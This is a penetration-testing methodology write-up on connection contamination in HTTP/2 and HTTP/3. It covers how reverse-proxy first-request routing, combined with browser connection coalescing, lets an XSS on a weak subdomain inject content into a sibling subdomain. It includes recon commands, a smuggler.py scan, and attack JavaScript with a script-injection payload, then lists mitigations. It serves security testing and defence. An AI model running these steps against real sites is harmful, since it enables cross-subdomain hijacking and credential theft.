# HTTP/3 Connection Contamination via First-Request Routing

**CVE:** N/A (architectural weakness)
**Status:** No fix / known behavior

## Overview

HTTP/2 and HTTP/3 connection coalescing + reverse proxy first-request routing enables connection contamination. Proxy routes all requests on connection based on first request's Host header; browser coalesces connections to different hostnames sharing same IP and TLS certificate → attacker exploits XSS on one subdomain to attack another behind same proxy.

HTTP/3 (RFC 9114) removes IP address match requirement for coalescing, expanding attack surface — wildcard cert no longer requires MITM to exploit sibling domains.

## Indicators of Vulnerability

- Two or more subdomains resolve to same IP (shared reverse proxy)
- Subdomains share TLS certificate (wildcard `*.target.example.com` or multi-SAN)
- Reverse proxy performs first-request routing (all connection requests routed to backend of first request's Host)
- XSS on lower-trust subdomain (e.g., WordPress blog, marketing site, user-controlled subdomain)
- Target infrastructure supports HTTP/2 or HTTP/3

## Exploitation Methodology

1. Identify two subdomains → same IP, one with XSS, one with sensitive functionality
2. Confirm shared TLS cert (wildcard or multi-SAN)
3. Test first-request routing: Caido Replay with HTTP/2 connection reuse — send request to one hostname then another on same connection; if second served by first backend → confirmed
4. From XSS on lower-trust subdomain, inject JS forcing connection coalescing + cross-subdomain request
5. Browser coalesces; first-request routing sends second request to wrong backend; browser accepts as originating from secure subdomain

## Example Requests and Responses

### Step 1: Identify shared infrastructure

```bash
# Confirm both subdomains resolve to the same IP (same reverse proxy)
nslookup wordpress.target.example.com
# Returns: 52.16.179.7

nslookup secure.target.example.com
# Returns: 52.16.179.7 (same reverse proxy)

# Confirm wildcard certificate covers both subdomains
openssl s_client -connect 52.16.179.7:443
# subject=/CN=*.target.example.com
```

### Step 2: Test for first-request routing

In Caido Replay with HTTP/2 connection reuse enabled, send request to one hostname then immediately send request to another on same connection. If second request served by first hostname's backend → first-request routing confirmed.

Alternatively: `python3 smuggler.py -u https://target.com`

### Step 3: Exploit via XSS on weaker subdomain

```javascript
// From XSS on wordpress.target.example.com:

// Establish HTTP/2+ connection to the lower-trust subdomain first
fetch('https://wordpress.target.example.com/', {credentials: 'include'})

// Browser coalesces subsequent requests — connection already established
// First-request routing sends this to the WordPress backend
// Browser believes the response comes from secure.target.example.com
location = 'https://secure.target.example.com/plugin/x?q=<script>stealPasswords()'
```

### Step 4: Verify coalescing in browser DevTools

```javascript
// Check Network tab Timing view — if second request has no "Initial connection"
// time and shares a Connection ID with the first, coalescing is confirmed
fetch('//wordpress.target.example.com/', {mode: 'no-cors', credentials: 'include'}).then(() => {
    fetch('//secure.target.example.com/', {mode: 'no-cors', credentials: 'include'})
})
```

## Validation

```bash
# Find subdomains sharing the same IP
dig +short wordpress.target.example.com
dig +short secure.target.example.com

# Confirm wildcard or multi-SAN certificate covers both
echo | openssl s_client -connect <shared-ip>:443 -servername wordpress.target.example.com 2>/dev/null \
  | openssl x509 -noout -subject -ext subjectAltName

# Confirm HTTP/2 support on the target
curl -sI --http2 https://target.example.com | grep -i "http/2"

# Scan with smuggler CLI for Connection-State attacks
python3 smuggler.py -u https://target.example.com
```

Successful exploitation enables:
- Cross-subdomain request forgery without MITM
- SameSite cookie bypass
- Content injection into secure subdomain from compromised one

## Key Takeaways

- Requires both: (1) connection coalescing across subdomains, (2) first-request routing at proxy
- HTTP/3 removes same-IP requirement → wildcard cert alone sufficient without MITM
- Client-side attack — requires victim browser to visit attacker-controlled page (XSS entry point)
- Currently rare; first-request routing with HTTP/2 causes intermittent breakage for legit users
- Mitigations: no first-request routing at proxy; avoid wildcard TLS certs where subdomain trust levels differ
